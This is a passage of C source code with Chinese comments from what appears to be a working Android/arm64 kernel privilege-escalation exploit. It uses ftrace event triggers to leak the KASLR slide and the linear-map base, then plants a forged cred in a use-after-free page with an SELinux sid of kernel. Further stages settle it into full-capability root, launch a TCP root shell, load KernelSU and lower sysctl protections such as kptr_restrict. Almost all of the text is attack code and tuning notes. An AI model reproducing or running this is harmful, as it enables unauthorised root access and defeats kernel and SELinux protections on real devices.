        CPU_ZERO(&allowed);
        if (!sched_getaffinity(0, sizeof(allowed), &allowed))
            for (int c = 0; c < CPU_SETSIZE && p + 8 < sizeof(mask); c++)
                if (CPU_ISSET(c, &allowed))
                    p += (size_t)snprintf(mask + p, sizeof(mask) - p, "%d,", c);
        LOG_WARN("[timer_probe] pin_cpu(0) 失败 errno=%d，允许集合=%s"
                 "（记录分散到多核，已按全 CPU 采集，不影响样本量）",
                 errno, mask[0] ? mask : "?");
        g_timer_pin_failed = 1;
    } else {
        LOG_V1("[timer_probe] pin_cpu(0) 成功");
        g_timer_pin_failed = 0;
    }
    for (int i = 0; i < n; i++) {
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &ids[i])) break;
        made++;
        /* 窗口内不再 kick / stir：事件在 arm 阶段就应该被 stir 到
         * hard-enabled（enable 回读 "1" 而不是 "1*"），之后每次
         * timer_create 都会自然进环。窗口内制造 rss 事件只会往环里
         * 灌噪声，覆盖掉刚写进去的 k_itimer 记录。 */
    }
    /* hold 期间纯等待，同样不 kick：事件已经 enable，soft-disable 只有
     * disarm_all() 的 disable_event trigger 才会触发。 */
    for (int s = 0; s < hold_sec * 10; s++) {
        struct timespec nap = { .tv_sec = 0, .tv_nsec = 100000000L };
        nanosleep(&nap, NULL);
    }
    for (int i = 0; i < made; i++) timer_delete(ids[i]);
    free(ids);
    STAGE_LOG_V1("made=%d", made);
    return made;
}

/* ==========================================================================
 * [1] 校准 A —— KASLR slide
 * 原理：所有 k_itimer 分配记录的 call_site 都是 do_timer_create+0xA8 的
 * 运行时地址 = timer_link + slide。取众数再减去静态 timer_link 即得 slide。
 * ========================================================================== */
static int stage_a_calibrate_slide(void)
{
    uint8_t *buf = raw_buf(4U << 20);
    uint64_t *sites = NULL;
    size_t used, nsites = 0, cap = 4096;
    uint64_t best_site = 0;
    int best_count = 0;
    struct cap_ctx cap_ctx;
    if (!buf) return -1;

    disarm_all();
    /* 采集顺序（对齐上游 calib.c:calib_a_main）：
     *   关 tracing -> 清 trace -> 设 buffer -> arm（stir 跨 64 页阈值，
     *   把 enable_event 真正推到 hard-enabled）-> 清掉 arm 噪声
     *   -> 起 reader -> 开 tracing -> probe 子进程边写边读。
     *
     * 两个关键点：
     *   ① enable_event 的执行不依赖 tracing_on，所以在 tracing_on=0 时
     *      就能把事件 stir 成 enable=1；开 tracing 之后每条记录都会进环。
     *   ② reader 必须在 tracing_on=1 之前起来。trace_pipe_raw 是消费式
     *      pipe，事后才 open 会立刻 EOF —— 这就是 raw=0 的直接原因。 */
    write_file(TRACE "/tracing_on", "0\n");
    write_file_mode(TRACE "/trace", "", O_TRUNC);
    /* disarm_all() 把 buffer 压到 7 KB/核，这里必须设回去并回读真实值 */
    set_buffer_kb(16384);
    if (arm_kmem_cache_alloc()) return -1;   /* arm_kmem_event 已打印具体原因 */
    if (write_file(TRACE "/events/kmem/rss_stat/enable", "1\n"))
        LOG_WARN("[arm] rss_stat/enable 写入失败 errno=%d (%s)：rss_stat 事件起不来，"
                 "trigger 永远不会命中", errno, strerror(errno));
    /* arm 已经 stir 过一轮；这里再确认一次，仍不是 "1" 就先说清楚，
     * 免得又跑出一份 raw=0 的日志让人猜。 */
    if (wait_event_enabled("kmem_cache_alloc", 4))
        LOG_WARN("[arm] kmem_cache_alloc 回读仍不是 1（soft-disabled）："
                 "本轮窗口大概率零记录");
    /* arm/stir 阶段的记录全是噪声，进窗口前清掉 */
    write_file_mode(TRACE "/trace", "", O_TRUNC);
    if (cap_start(&cap_ctx, buf, 4U << 20, online_cpus())) {
        disarm_all();
        return -1;
    }
    if (write_file(TRACE "/tracing_on", "1\n")) {
        cap_finish(&cap_ctx);
        disarm_all();
        return -1;
    }
    LOG_V1("[probe] tracing_on=1 kmem_enable=%s rss_stat_enable=%s",
           event_state("kmem_cache_alloc") == 1 ? "1" : "0",
           event_state("rss_stat") == 1 ? "1" : "0");

    /* probe 放子进程，父进程全程 poll 排空 pipe —— reader 边写边读，
     * 记录不用指望 ring buffer 留到事后（这正是 raw=0 的直接原因）。
     * hold 2 秒是安全的：reader 一直在消费，环不会覆盖。 */
    {
        pid_t pid = fork();
        if (pid == 0) {
            set_proc_name("probe");
            _exit(timer_probe(2048, 2) == 0 ? 0 : 2);
        }
        if (pid > 0) {
            int st = 0;
            cap_poll(&cap_ctx, mono_ms() + 7000);
            while (waitpid(pid, &st, 0) < 0 && errno == EINTR) { }
            /* 兜底：若 arm 没把事件推到 hard-enabled，窗口末尾再跨一次阈值 */
            if (event_state("kmem_cache_alloc") != 1) {
                LOG_WARN("[window] 事件仍是 soft，窗口末尾补 stir 4 轮");
                stir_rss(4);
            }
            usleep(150000);
        } else {
            LOG_WARN("[probe] fork 失败，probe 在本进程内跑（无并发采集）");
            timer_probe(2048, 2);
        }
    }

    write_file(TRACE "/tracing_on", "0\n");
    write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");
    cap_poll(&cap_ctx, mono_ms() + 300);
    cap_finish(&cap_ctx);
    used = cap_ctx.len;
    STAGE_LOG("calib_a 采集完成 raw=%zu 字节", used);
    if (!used) {
        STAGE_LOG("窗口内零记录：kmem_enable=%s rss_stat=%s —— 事件没真正启用或 "
                  "reader 没读到；看下面 [evidence]/[top]",
                  event_state("kmem_cache_alloc") == 1 ? "1" : "0/1*",
                  event_state("rss_stat") == 1 ? "1" : "0/1*");
        snapshot_trace_evidence();
        verbose_event_state("kmem_cache_alloc");
        verbose_event_state("rss_stat");
        dump_trace_evidence();
        return -1;
    }

    sites = malloc(cap * sizeof(*sites));
    if (!sites) return -1;
    size_t n_scan = 0, n_drop_size = 0, n_drop_ptr = 0, n_drop_site = 0;
    /* 尺寸判定必须是 req == alloc == 候选尺寸（严格相等）。
     *
     * 之前写成「任一命中」，理由是「真机 alloc=0x140，被
     * SLAB_HWCACHE_ALIGN 放大」。那条 0x140 其实是错位读出的假值：
     * posix_timers_cache 的 obj_size 就是 264，bytes_req 与 bytes_alloc
     * 都等于 0x108。放宽成「任一」之后，1 字节步进扫描里大量错位窗口
     * 被误收 —— 上一轮「命中 call_site=73、众数差 812 GiB」就是这么来的。
     * 这里改回上游 calib_core.c:calib_scan_kitimer 的严格相等，并把
     * 上游同款的 4 个候选尺寸一起试。 */
    uint64_t sizes[4];
    size_t n_sizes = 0;
    sizes[n_sizes++] = P.kitimer_size;
    if (P.kitimer_size != 0x100) sizes[n_sizes++] = 0x100;
    if (P.kitimer_size != 0x110) sizes[n_sizes++] = 0x110;
    if (P.kitimer_size != 0x118) sizes[n_sizes++] = 0x118;
    for (size_t i = 24; i + 16 < used; i++) {
        uint64_t req = rd_u64(buf + i);
        uint64_t alloc = rd_u64(buf + i + 8);
        uint64_t ptr = rd_u64(buf + i - 8);
        uint64_t site = rd_u64(buf + i - 16);
        int match = 0;
        n_scan++;
        for (size_t s = 0; s < n_sizes; s++)
            if (req == sizes[s] && alloc == sizes[s]) { match = 1; break; }
        if (!match) { n_drop_size++; continue; }
        if ((ptr >> 48) != 0xffff || (ptr & 7)) { n_drop_ptr++; continue; }
        if ((site >> 48) != 0xffff) { n_drop_site++; continue; }
        if (nsites == cap) {
            uint64_t *p = realloc(sites, cap * 2 * sizeof(*sites));
            if (!p) break;
            sites = p; cap *= 2;
        }
        sites[nsites++] = site;
    }
    LOG_V1("[calib_a] raw 字节=%zu 扫描偏移=%zu 命中 call_site=%zu"
           " 丢弃(尺寸=%zu/指针=%zu/调用点=%zu) sizes=[%#" PRIx64 ",%#" PRIx64
           ",%#" PRIx64 ",%#" PRIx64 "]",
           used, n_scan, nsites, n_drop_size, n_drop_ptr, n_drop_site,
           sizes[0], n_sizes > 1 ? sizes[1] : 0,
           n_sizes > 2 ? sizes[2] : 0, n_sizes > 3 ? sizes[3] : 0);
    if (!nsites) {
        STAGE_LOG("未找到 k_itimer 记录");
        dump_raw_hex(buf, used);
        dump_kmem_size_hist(buf, used);
        dump_top_kernel_values(buf, used);
        dump_slide_candidates(buf, used);
        dump_trace_evidence();
        free(sites);
        return -1;
    }
    qsort(sites, nsites, sizeof(*sites), cmp_u64);
    for (size_t i = 0; i < nsites; ) {
        size_t j = i + 1;
        while (j < nsites && sites[j] == sites[i]) j++;
        if ((int)(j - i) > best_count) { best_count = (int)(j - i); best_site = sites[i]; }
        i = j;
    }
    free(sites);
    LOG_V1("[calib_a] 众数 site=%#" PRIx64 " count=%d timer_link=%#" PRIx64
           " 差值=%s%#" PRIx64, best_site, best_count, P.timer_link,
           best_site >= P.timer_link ? "" : "-",
           best_site >= P.timer_link ? best_site - P.timer_link
                                     : P.timer_link - best_site);
    if (best_site < P.timer_link) {
        STAGE_LOG("call_site 众数异常（低于画像链接地址）");
        dump_top_kernel_values(buf, used);
        dump_trace_evidence();
        return -1;
    }
    g_slide = best_site - P.timer_link;
    /* 2 MiB 对齐是 arm64 KASLR 的硬约束（MIN_KIMG_ALIGN）。以前这里只打
     * 一行警告就继续用，结果把 0x1c2bc9d35 这种噪声当 slide 喂给校准 B，
     * 后面全链失败还看不出原因。现在直接判失败。 */
    if (g_slide & (GK_SZ_2M - 1)) {
        STAGE_LOG("slide 未按 2MiB 对齐（%#" PRIx64 "，count=%d），判为噪声候选，"
                  "本轮放弃", g_slide, best_count);
        dump_top_kernel_values(buf, used);
        dump_slide_candidates(buf, used);
        dump_kmem_size_hist(buf, used);
        dump_trace_evidence();
        return -1;
    }
    /* 公式窗口校验：offset = BIT(VA_BITS_MIN-3) + (seed & mask)，39 位 VA
     * 只能落在 [64 GiB, 192 GiB]。窗口外的高票地址通常来自 vmemmap
     * （0xfffffffdxxxxxxxx），不是 do_timer_create 的 call_site —— 写原语
     * 拿它算目标地址会直接踩坏内核，宁可在这里判死。窗口由 target.h 的
     * TARGET_VA_BITS 编译期算出，没有命令行开关。 */
    if (!slide_in_window(g_slide)) {
        STAGE_LOG("slide 不在 KASLR 公式窗口：%#" PRIx64 "（窗口 [%#" PRIx64
                  ", %#" PRIx64 "]，VA_BITS=%d，2MiB 步进）",
                  g_slide, (uint64_t)GK_SLIDE_MIN, (uint64_t)GK_SLIDE_MAX,
                  TARGET_VA_BITS);
        STAGE_LOG("判别：看下面 [top] 的最高票地址 —— 若它落在 0xfffffffd…"
                  "（vmemmap）或票数个位数，就是假 call_site，换画像重采");
        dump_top_kernel_values(buf, used);
        dump_slide_candidates(buf, used);
        dump_trace_evidence();
        return -1;
    }
    /* 票数只做警告、不再判死。上游 calib_a 的判据是 count>=64 就算稳，
     * 实测 202 票（2048 次 create，reader 只来得及收 10%）也能一次算对。
     * 之前用「count*16 < made」当硬门槛，把这类正常结果直接扔掉。 */
    if (best_count < 64) {
        LOG_WARN("[calib_a] 众数票数只有 %d（<64）：样本偏少，结果可能不稳",
                 best_count);
        dump_kmem_size_hist(buf, used);
    }
    STAGE_LOG("site=%#" PRIx64 " count=%d slide=%#" PRIx64 " _text=%#" PRIx64,
              best_site, best_count, g_slide, UINT64_C(0xffffffc008000000) + g_slide);
    disarm_kmem_cache_alloc();
    /* 协议行。调用方只认这一行，上面那条人读日志它解析不了 ——
     * 少了这行，「地址明明泄露出来了，调用方还是报失败」。 */
    marker("C98260_SLIDE=0x%" PRIx64, g_slide);
    return 0;
}

/* ==========================================================================
 * [2] 校准 B —— page_offset（线性映射基址）
 * 原理：同一窗口里同时采
 *   (a) mm_page_alloc(order=1) 的物理 PFN 集合（text trace，未哈希）
 *   (b) k_itimer 的虚拟地址集合（raw trace，按 call_site=timer_link+slide 过滤）
 * 把 (b) 去重成 8KB 对齐的 slab 页，扫描候选基址 L：
 *   正确的 L 会让 (ptr - L) >> 12 大量命中 (a)。命中最多者即 PAGE_OFFSET。
 * ========================================================================== */
#define SCAN_START UINT64_C(0xffffff7e00000000)
#define LMAP_END   UINT64_C(0xffffff8c00000000)
#define SCAN_STEP  UINT64_C(0x200000)

/* 从单个 text trace 文件提取 mm_page_alloc(order=1) 的物理 PFN。 */
static void scan_order1_file(const char *path, uint64_t **pv, size_t *pn,
                             size_t *pcap, size_t *n_alloc_lines,
                             size_t *n_order1, size_t *n_files)
{
    char line[8192];
    FILE *f = fopen(path, "r");
    if (!f) {
        LOG_V2("[trace] 打不开 %s errno=%d (%s)", path, errno, strerror(errno));
        return;
    }
    LOG_V2("[trace] 读取 text trace：%s", path);
    (*n_files)++;
    while (fgets(line, sizeof(line), f)) {
        const char *p;
        uint64_t pfn;
        if (!strstr(line, "mm_page_alloc")) continue;
        (*n_alloc_lines)++;
        p = strstr(line, "order=1");
        if (!p) continue;
        /* 排除 order=10/11/12.. 的误匹配 */
        if (p[7] >= '0' && p[7] <= '9') continue;
        (*n_order1)++;
        pfn = parse_pfn(line);
        if (pfn == UINT64_MAX) continue;
        if (*pn == *pcap) {
            uint64_t *q = realloc(*pv, *pcap * 2 * sizeof(**pv));
            if (!q) break;
            *pv = q; *pcap *= 2;
        }
        if (*pn < 3) LOG_V3("[trace] order=1 样本：%.160s", line);
        (*pv)[(*pn)++] = pfn;
    }
    fclose(f);
}

/* 校准 B 的 (a) 侧样本：order=1 页分配的物理 PFN 集合。
 * 只读全局 TRACE "/trace"、或只读 per_cpu/cpuN/trace，在部分 ROM 上都为空，
 * 于是 order1_pfns=0、扫描循环没有样本、校准 B 必然降级为兜底值。
 * 这里两种都采并输出诊断计数，真机一眼即可定位断点在哪一层。 */
static uint64_t *collect_order1_pfns(size_t *out_n)
{
    size_t cap = 4096, n = 0;
    size_t n_alloc = 0, n_order1 = 0, n_files = 0;
    uint64_t *v = malloc(cap * sizeof(*v));
    char path[128];
    if (!v) return NULL;

    /* 全局 trace 优先：校准 B 的主要数据来源 */
    scan_order1_file(TRACE "/trace", &v, &n, &cap,
                     &n_alloc, &n_order1, &n_files);
    /* per_cpu 补充：某些 ROM 的全局 /trace 会被截断或为空 */
    for (int cpu = 0; cpu < cpu_count(); cpu++) {
        snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace", cpu);
        scan_order1_file(path, &v, &n, &cap,
                         &n_alloc, &n_order1, &n_files);
    }
    qsort(v, n, sizeof(*v), cmp_u64);
    /* 全局与 per_cpu 内容重叠，去重避免命中计数虚高 */
    if (n) {
        size_t w = 1;
        for (size_t i = 1; i < n; i++)
            if (v[i] != v[w - 1]) v[w++] = v[i];
        n = w;
    }
    STAGE_LOG("text trace: 可读文件=%zu mm_page_alloc 行=%zu"
              " order=1 行=%zu 有效 PFN=%zu（去重后）",
              n_files, n_alloc, n_order1, n);
    if (!n)
        LOG_WARN("未取到任何 order=1 PFN；请确认 "
                 "events/kmem/mm_page_alloc/enable 确实为 1，"
                 "且内核 text trace 会打印 pfn= 字段");
    *out_n = n;
    return v;
}

/* page_offset 的可核对形式：内核 die 打印的 "PHYS_OFFSET:" 就是
 * 0xffffff8000000000 - page_offset。这个值对不上，pfn -> KVA 就会整体
 * 平移，E1/E3 写到的是别人的物理页 —— 症状是 uid 永远不清零，而不是报错。
 * 4K 页内核的直接映射恒从 0xffffff8000000000 起（低 1GB 为空洞）。 */
#define LMAP_VA_BASE  UINT64_C(0xffffff8000000000)
static void log_page_offset_hint(const char *src)
{
    uint64_t phys = LMAP_VA_BASE - P.page_offset;
    STAGE_LOG_V1("page_offset=%#" PRIx64 "（%s）隐含 PHYS_OFFSET=%#" PRIx64
                 "；与本机 dmesg 的 \"PHYS_OFFSET:\" 不一致就是表的基址错了",
                 P.page_offset, src, phys);
}

static int stage_b_calibrate_lmap(void)
{
    uint8_t *buf = raw_buf(8U << 20);
    uint64_t *ptrs = NULL, *pages = NULL, *pfns;
    size_t used, n_ptrs = 0, n_pages = 0, n_pfns = 0, cap = 4096;
    uint64_t site_link = slide_addr(P.timer_link);
    uint64_t best_base = 0;
    uint64_t best_score = 0;
    if (!buf) return -1;

    disarm_all();
    write_file(TRACE "/buffer_size_kb", "65536\n");
    if (arm_kmem_event("kmem_cache_alloc")) return -1;
    /* 关键修复：mm_page_alloc 必须真正启用；早期版本裸 write_file 且不检查
     * 返回值，事件没起来时 text trace 一行都没有，order1_pfns 必然为 0。 */
    if (arm_kmem_event("mm_page_alloc")) return -1;
    /* rss_stat 在整个 timer_probe 窗口保持开启，让 trigger 回退持续生效 */
    write_file(TRACE "/events/kmem/rss_stat/enable", "1\n");
    kick_rss();
    write_file_mode(TRACE "/trace", "", O_TRUNC);
    if (trace_off_on()) return -1;

    timer_probe(4096, 1);

    write_file(TRACE "/tracing_on", "0\n");
    write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");
    pfns = collect_order1_pfns(&n_pfns);

    /* 兜底：若 text trace 仍无 order=1 样本，强制挂 trigger 再采一轮。
     * 此时 raw trace 还没被 capture_raw_cpu 消费，重跑 probe 不会丢样本。 */
    if (!n_pfns) {
        LOG_WARN("首轮无 order=1 样本，强制 trigger 重新启用 mm_page_alloc 并重试一次");
        trigger_cmd("enable_event:kmem:mm_page_alloc\n");
        write_file(TRACE "/events/kmem/rss_stat/enable", "1\n");
        kick_rss();
        write_file_mode(TRACE "/trace", "", O_TRUNC);
        if (trace_off_on()) return -1;
        timer_probe(4096, 1);
        write_file(TRACE "/tracing_on", "0\n");
        write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");
        free(pfns);
        pfns = collect_order1_pfns(&n_pfns);
    }

    /* raw trace 来自所有 CPU，probe 可能跑在任意 CPU 上 */
    ptrs = malloc(cap * sizeof(*ptrs));
    if (!ptrs || !pfns) { free(ptrs); free(pfns); return -1; }
    for (int cpu = 0; cpu < cpu_count(); cpu++) {
        used = capture_raw_cpu(cpu, buf, 8U << 20);
        for (size_t i = 24; i + 16 < used; i++) {
            uint64_t req = rd_u64(buf + i);
            uint64_t ptr = rd_u64(buf + i - 8);
            uint64_t site = rd_u64(buf + i - 16);
            if (req != P.kitimer_size) continue;
            if (site != site_link) continue;
            if ((ptr >> 48) != 0xffff || (ptr & 7)) continue;
            if (n_ptrs == cap) {
                uint64_t *p = realloc(ptrs, cap * 2 * sizeof(*ptrs));
                if (!p) break;
                ptrs = p; cap *= 2;
            }
            ptrs[n_ptrs++] = ptr;
        }
    }
    /* 去重成 8KB 对齐的 slab 页（order-1 = 2 页） */
    pages = malloc((n_ptrs ? n_ptrs : 1) * sizeof(*pages));
    if (pages) {
        for (size_t i = 0; i < n_ptrs; i++) pages[i] = ptrs[i] & ~UINT64_C(0x1fff);
        qsort(pages, n_ptrs, sizeof(*pages), cmp_u64);
        for (size_t i = 0; i < n_ptrs; i++)
            if (n_pages == 0 || pages[n_pages - 1] != pages[i])
                pages[n_pages++] = pages[i];
    }
    STAGE_LOG("k_itimer=%zu slab_pages=%zu order1_pfns=%zu site=%#" PRIx64,
              n_ptrs, n_pages, n_pfns, site_link);
    if (g_verbose >= 2) {
        for (size_t i = 0; i < n_pfns && i < 8; i++)
            LOG_V2("[calib_b] pfn[%zu]=%#" PRIx64, i, pfns[i]);
        for (size_t i = 0; i < n_pages && i < 8; i++)
            LOG_V2("[calib_b] slab_page[%zu]=%#" PRIx64, i, pages[i]);
    }

    if (n_pages && n_pfns) {
        for (uint64_t L = SCAN_START; L < LMAP_END; L += SCAN_STEP) {
            uint64_t score = 0;
            for (size_t i = 0; i < n_pages; i++) {
                uint64_t pfn = (pages[i] - L) >> 12;
                if (bsearch(&pfn, pfns, n_pfns, sizeof(*pfns), cmp_u64)) score++;
            }
            if (score > best_score) { best_score = score; best_base = L; }
        }
    }
    LOG_V1("[calib_b] 扫描 %#" PRIx64 "..%#" PRIx64 " 步长=%#" PRIx64
           " 候选=%" PRIu64 " 最佳 base=%#" PRIx64 " score=%" PRIu64 "/%zu",
           (uint64_t)SCAN_START, (uint64_t)LMAP_END, (uint64_t)SCAN_STEP,
           (uint64_t)((LMAP_END - SCAN_START) / SCAN_STEP),
           best_base, best_score, n_pages);
    if (best_score) {
        P.page_offset = best_base;
        STAGE_LOG("page_offset=%#" PRIx64 "（实测）score=%" PRIu64 "/%zu",
                  best_base, best_score, n_pages);
        log_page_offset_hint("实测");
    } else {
        STAGE_LOG("无基址命中，退回画像默认值 %#" PRIx64, P.page_offset);
        LOG_WARN("校准 B 降级：后续 pfn -> KVA 全用表里的默认基址，"
                 "差 1GB 就会静默写错页");
        log_page_offset_hint("表默认");
    }
    free(ptrs); free(pages); free(pfns);
    disarm_all();
    return best_score ? 0 : -1;   /* 降级为 warning，不中止 */
}

/* ==========================================================================
 * [3] 地址泄漏 + cred_child
 * cred_child 是整条链里最关键的角色：它 fork 出来后立刻 mlockall() 锁住
 * 全部地址空间，后续伪造 cred 就放在它借来的、被 UAF 回收的页里。
 * ========================================================================== */
static int  g_wake[2]   = { -1, -1 };
static int  g_report[2] = { -1, -1 };
static pid_t g_cred_child_pid = -1;
static volatile sig_atomic_t g_daemon_mode;
static int g_rootd_forked;
/* settle 已经派给 fork 出来的子进程。假页那条 cred 不能再走 commit_creds，
 * 重复下发只会再 fork 一个，所以只兑现一次。 */
static int g_settle_done;
/* E3 落袋成功的标志：cred_child 持有的是 cred_jar 正规对象且 cap_effective
 * 非 0。main 用它决定终端提示语是「FULLCAP root」还是「残血 DAC root」。 */
static int g_caps_ok;
/* cred_child 的 current->cred 是否还指向伪造页。
 * plant 成功置 1、落袋成功清 0。为 1 时绝不能让它 fork/exec：
 * usage=0 的假 cred 一旦被 put 到 0，__put_cred 会 free 一块 skb 页。 */
static int g_fake_cred;
/* cred_child 最近一次 capget 的 errno，不是返回值。
 *
 * 必须存 errno，不能存返回值：不论 glibc 还是 bionic，syscall() 都是
 * 「统一错误区间」包装（glibc: cmn x0,#4095 后 cneg；bionic 同构），
 * 内核返回 -EACCES 时用户态拿到的是 rc=-1 且 errno=13。所以回执里
 * rc 恒为 0 或 -1，只有 errno 能区分 EPERM(1) / EACCES(13) / ESRCH(3)。
 * 想拿内核原始负数，只能用内联汇编直接 svc #0，绕开 libc。 */
static int g_capget_errno;

/* cred_child 自己读 /proc/self/status 的交叉验证快照。
 *
 * capget 走 security_capget() → selinux_capget() 的 avc 检查，假 cred 的 blob
 * sid 没修好时会 -EACCES，很容易和「cap 真没写进去」混淆。status 文件的
 * Cap* 行走 task_cred() 直读、不过 LSM 钩子，Uid/Gid 四元组还能看到 E1 三格
 * 8 字节写没覆盖到的 suid@12/sgid@16 —— 正好用来交叉验证真假 cred。 */
struct self_status_dump {
    uint32_t uid[4];   /* real, effective, saved, filesystem */
    uint32_t gid[4];
    uint64_t cap[5];   /* Inh, Prm, Eff, Bnd, Amb */
    int      have_uid, have_gid, have_cap;
};
static struct self_status_dump g_self_status;   /* 由 cred_child_status 填充 */

/* 判据采样：cred_child 在一个带 deadline 的轮询里，每轮先 getresuid/
 * getresgid 再 capget（连续快 syscall，不含 /proc 慢操作）。换页是异步、
 * 单向的——真 cred 的 cap_eff 恒 0，假页恒 FULLCAP，没有第三种——所以
 * 「轮询内抓到一次 CapEff!=0」就是 plant 成功的充分判据，无需猜 uid
 * 是不是内核地址（那依赖补刀有没有清 cred+8）。g_self_status 仅交叉验证。 */
struct atomic_cred_dump {
    uint32_t uid[4];   /* real, effective, saved, ~0u（getresuid 无 fsuid 通道） */
    uint32_t gid[4];
    int      have;
    int      have_res;   /* getresuid/getresgid 是否成功；失败兜底值不进判据 */
    int      poll_ok;    /* 1 = 轮询内抓到 CapEff!=0（plant 成功） */
    int      poll_n;     /* 抓到时是第几轮（1 起） */
    int      poll_lat;   /* 抓到时的毫秒数（即 poll_n-1，1ms/轮） */
};
static struct atomic_cred_dump g_atomic_cred;

/* 提权后动作的前置声明（stage_h 里实现） */
static void run_rootd(void);

/* ---- SELinux 域校正 -------------------------------------------------------
 * 伪造 cred 时 security blob 里的 sid 只能是 sidtab 里真实存在的值，我们填
 * 的是 SECINITSID_KERNEL(1)；填 0 的话 capget/capset 直接 EACCES，E3 连
 * settle 都走不到。代价是 settle 的 capset 会 commit_creds，把这个 sid 连同
 * uid/cap 一起复制进新的真 cred —— 于是 cred_child 及其所有后代（rootd、
 * 管理器 starter/server、netshell 的 sh）域都是 u:r:kernel:s0。
 *
 * kernel 是内核线程的域，几乎没有任何 app 侧授权：进程能起（exec 只要 DAC
 * root），但往 servicemanager addService、调 cmd 这些要域权限的动作全被拒，
 * 外部表现就是「提权成功、管理器却显示未运行 / Can't find service」。
 *
 * 所以在 fork 后代之前把域切回一个正常域。写 /proc/self/attr/current 只影响
 * 本进程，之后 fork/exec 的子进程全部继承，必须在 fork rootd/管理器之前做。
 * permissive 下放行；enforcing 下会 EACCES，失败只记日志，不影响已拿到的
 * uid/cap，只是管理器仍然注册不上。
 */
static int proc_attr_current(char *out, size_t cap)
{
    int fd;
    ssize_t n;

    if (!out || cap < 2) return -1;
    out[0] = 0;
    fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    n = read(fd, out, cap - 1);
    close(fd);
    if (n <= 0) { out[0] = 0; return -1; }
    out[n] = 0;
    /* procfs 读出来带尾部换行，日志里不要 */
    while (n > 0 && (out[n - 1] == '\n' || out[n - 1] == '\r'))
        out[--n] = 0;
    return 0;
}

/* 返回 0 成功；负 errno 失败。内核 selinux_setprocattr 接受带/不带尾部换行。 */
static int selinux_set_current(const char *ctx)
{
    int fd, e;
    ssize_t n;
    size_t len = strlen(ctx);

    if (len == 0) return -EINVAL;
    fd = open("/proc/self/attr/current", O_WRONLY | O_CLOEXEC);
    if (fd < 0) return -errno;
    n = write(fd, ctx, len);
    e = (n == (ssize_t)len) ? 0 : -errno;
    close(fd);
    return e;
}

/* 已经是 shell 域就直接返回 0（settle 正常路径走过这里，零成本跳过）。 */
static int ensure_shell_domain(void)
{
    char cur[48];

    if (proc_attr_current(cur, sizeof(cur)) == 0 &&
        !strncmp(cur, "u:r:shell:", 10))
        return 0;
    return selinux_set_current("u:r:shell:s0");
}

/* capset 是为触发 prepare_creds() 选的：参数合法时它无条件在 cred_jar
 * 上分配一个进程独占的新 cred，且不需要任何特权（把 caps 设成 0/0/0 是
 * 合法子集）。这一次分配就是 ftrace 里要抓的目标。 */
#define CRED_CAPSET_CMD 0xCC
/* netshell 拉起：复用 exec 同款已验证通道，让 cred_child(uid=0) fork 出的
 * 子进程 exec 自身 --root-shell（纯 TCP 监听），绕开 rootd 那个 bind 常失败
 * 的 AF_UNIX socket。 */
#define CRED_NETSHELL_CMD 0xDE
/* 提权后启动 KernelSU：cred_child(uid=0) 把定位到的 ksud so 复制到
 * /data/adb/ksud（0755），再 fork 孙进程以 shell 域 exec
 * `/data/adb/ksud late-load --package-name <pkg>`。 */
#define CRED_KSUD_CMD 0xC4
/* E1 只把 cred_child 变成 uid=0，主进程此时还没 root。panic_on_oops /
 * kptr_restrict / perf_event_paranoid 都是 0644 root，DAC 就够写，不需要
 * 任何 cap —— 让 uid=0 的子进程代写，主进程只读回执。 */
#define CRED_SYSCTL_CMD 0xDF
/* 只问一次 uid/euid。不能借用默认分支：那里带「uid=0 就 fork rootd」的
 * 副作用，而 rootd 应该由拿到 cap 的主进程在 E3 之后统一 fork 一次，
 * 两处都 fork 会让两个进程抢同一个 AF_UNIX 路径。 */
#define CRED_UID_CMD    0xC0
/* E3 的判定对象必须是 cred_child，不是主进程。
 *
 * plant 轮写的是 g_task->cred，而 g_task 来自 trace 里 copy_process 的
 * kmem_cache_alloc：那一次分配发生在主进程上下文（所以记录里的
 * trace_entry.pid == getpid() 成立），但 ptr 是 dup_task_struct() 给
 * 子进程造的 task_struct。于是 g_task 一直是 cred_child 的，写原语改的
 * 也是 cred_child->cred。主进程从头到尾没被碰过，用 getpid() 去读
 * CapEff 必然 0 —— 这就是 E3 四轮全「失败」、最后只剩残血 root 的原因。
 *
 * 也不能用 read_cap_eff(g_cred_child_pid)：/proc/pid/status 的 Cap* 行要
 * 过 ptrace_may_access，主进程 uid=2000 去读 uid=0 的目标会被判 0。
 * 只能让子进程自己 capget。
 *
 * 但 capget 不是「无钩子」的：security_capget() 会依次调 cap_capget()
 * 和 selinux_capget()，后者 avc_has_perm(current_sid(), task_sid_obj(),
 * PROCESS, PROCESS__GETCAP)。假 cred 的 security blob 若是全零，sid=0
 * 在 sidtab 里不存在，enforcing 下直接 -EACCES（不是 -EINVAL，6.1 的
 * security_compute_av 是 void），permissive 下放行但每次刷 pr_err。
 * 所以 build_stream_pattern() 必须把 blob 的 osid/sid 填成
 * SECINITSID_KERNEL(1)，这条命令才可用。 */
#define CRED_STATUS_CMD 0xC1
/* 落袋：假 cred 的 usage 是 0。带着它 fork 一次变成 1，子进程 exec 或退出
 * 时 put_cred 减回 0，__put_cred 就会 kmem_cache_free 一块根本不归 cred_jar
 * 的 skb 页 —— 这是「E3 看着成功、起 netshell 时炸」的那颗雷。
 *
 * 所以拿到 FULLCAP 之后立刻 capset 一次：prepare_creds() 从假 cred 复制
 * 一份真正分配在 cred_jar 里的对象，commit_creds() 再 put 掉旧的假 cred
 * （0-1 != 0，不会 free）。此后进程与伪造页脱钩，fork/exec/退出都安全。
 *
 * capset 同样要过 SELinux：security_capset() -> selinux_capset() ->
 * avc_has_perm(cred_sid(old), cred_sid(new), PROCESS, PROCESS__SETCAP)。
 * old 是假 cred、new 是 prepare_creds 刚复制出来的，两者的 sid 都来自
 * 那块 blob —— 所以 blob 填 1 是这一整条路能走通的前提，不是可选项。 */
#define CRED_SETTLE_CMD 0xC2

#define CAP_VERSION_3   0x20080522u
struct cred_cap_hdr { uint32_t version; int32_t pid; };
struct cred_cap_data { uint32_t effective, permitted, inheritable; };

/* fork+exec 一个程序，收 stdout+stderr，超时就 kill。
 * 返回 0=跑完（退出码另算），-1=fork/pipe 失败，-2=超时。 */
static int exec_capture(const char *path, char *const argv[],
                        char *out, size_t outsz, int timeout_ms)
{
    int pfd[2];
    pid_t p;
